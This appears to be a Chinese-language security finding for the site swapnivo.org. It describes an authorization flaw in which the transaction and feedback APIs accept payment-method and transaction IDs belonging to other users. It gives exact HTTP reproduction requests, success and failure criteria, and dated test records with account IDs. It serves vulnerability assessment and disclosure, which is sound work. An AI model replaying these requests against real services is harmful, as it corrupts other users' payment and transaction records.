# swapnivo.org 写接口外键归属校验缺失：跨用户引用他人 paymentMethodId / transactionId（IDOR write path）

## 原理与影响
POST /api/transactions 的 `paymentMethodId`（→ transactions.payment_method_id）与 POST /api/feedback 的 `transactionId`（→ feedback.transaction_id）只依赖数据库外键的**存在性**校验，不校验被引用对象是否属于当前会话用户。已登录用户可把自己的交易/反馈挂到他人（受害者）名下的支付方式或交易上，userId 保持为攻击者自己。

- payment_methods 表含敏感收款字段：account_name / account_number / bank_name / routing_number（bank_transfer）、identifier（usdt_bep20/usdt_trc20/paypal/cash_app 等 8 通道）。
- 当前无数据红利（读回面阴性，见下）：交易列表仅回显 paymentMethodId 字段、不内嵌支付方式对象。但任何按 paymentMethodId join 展示/导出/结算的功能（管理面、通知、打款）都会把他人收款账户错误关联到攻击者对象 → 记录混淆/错误结算风险。
- 影响定级 low：写路径数据完整性/跨租户引用污染，未泄露他人支付明细。

读回面阴性对照（避免重复探测）：
- GET /api/transactions 列表：仅 paymentMethodId 字段，无 accountName/identifier/bankName 等敏感字段（564B 级响应）。
- GET /api/transactions/:id、GET /api/payment-methods/:id：无单对象端点，回退 SPA index.html。
- 跨用户 DELETE /api/payment-methods/:id → 404 {"message":"Payment method not found"}；PATCH /api/transactions/:id/cancel → 403 {"message":"Unauthorized"}（写/删有归属校验，只有创建引用点缺）。

## 前置条件
1. 两个普通账号：攻击者 A、受害者 B（均 POST /api/signup 自助注册，注册即 emailVerified=true；密码自拟，本测试值 <REDACTED>），各自 POST /api/signin 取 connect.sid。
2. B 名下已有：① 一个 payment method：POST /api/payment-methods {"type":"paypal","accountName":"<标记>","identifier":"<标记@example.com>"} → 200 取 id；② 一条 transaction：POST /api/transactions（正常业务字段）→ 200 取 id。

## 复现与判据
① 正例（归属校验缺失）：
```
POST /api/transactions HTTP/2
Host: swapnivo.org
Cookie: connect.sid=<A会话>
Content-Type: application/json

{"cardType":"Amazon","cardValue":"25.00","cardCondition":"New","cardFormat":"Digital","cardNumber":"<测试标记>","imageUrls":[],"paymentMethodId":"<B 的 pm UUID>"}
```
→ HTTP 200，返回 {"id":"<新交易id>","userId":"<A 的 id>","paymentMethodId":"<B 的 pm id>","status":"pending"} —— userId 与 paymentMethodId 归属不一致即成立。

② 对照（证明校验只在 DB 外键层）：同一接口 paymentMethodId 用随机 UUID（11111111-2222-3333-4444-555555555555）→ HTTP 400 {"message":"insert or update on table \"transactions\" violates foreign key constraint \"transactions_payment_method_id_payment_methods_id_fk\""} —— 400 来自数据库 FK 约束而非应用归属检查（该错误回显本身已入库：swapnivo-api-transactions-postgres-fk-error-disclosure）。

③ 反馈接口同构：A POST /api/feedback {"transactionId":"<B 的交易 UUID>","rating":5,"comment":"<测试标记>","type":"general"} → HTTP 200 {"userId":"<A>","transactionId":"<B 的交易>"}。

④ 落库确认：A GET /api/transactions 列表含所建交易且 paymentMethodId=B 的 id（响应无支付方式详情字段）。

## 失败时常见原因
- 400 FK 错误 = 被引用 id 不存在（不是格式问题）。UUID 不可枚举，需先通过自有第二账号等渠道拿到有效目标 id（本测试用自有账号 B）。
- 若目标已修复，引用他人 id 会得到 403/自定义归属错误而非 FK 报错 —— 这是判据区分点。
- 401 = 会话缺失/过期，重新 signin。
- 提交非 UUID 字符串可能 400 参数校验错误，注意与 FK 400 区分（看 message 是否含 violates foreign key constraint）。

实测记录（2026-11-05，swapnivo.org，≤1 req/2s）：
- 组1：A=fka1793890341@example.com 用 B=fkb1793890341@example.com 的 pm e363d217-c6f1-4a14-802b-e27825dcfb03（paypal，accountName=B-SECRET-PAYPAL）建交易 4849f9d3-9e12-4199-abae-1bc9b8a3ce3f → 200，userId=5284e4fe-...（A）；A 用 B 交易 afd93c2c-7a2b-43ea-8a49-0ec366796a5d 建 feedback 1aa479fb-... → 200。
- 组2：A=fkabola_urtqezgg@example.com 引用 B=qb1793888046@example.com 的 usdt_trc20 pm ca18e232-045a-495e-9ec3-96af503b6979（accountName=BOLA-WRITE / identifier=TQbolaWriteTest...）→ 200 创建 e8c9138e-d3e5-4208-9845-f6d3ea835efa；对照组随机 UUID → 400 FK 报错。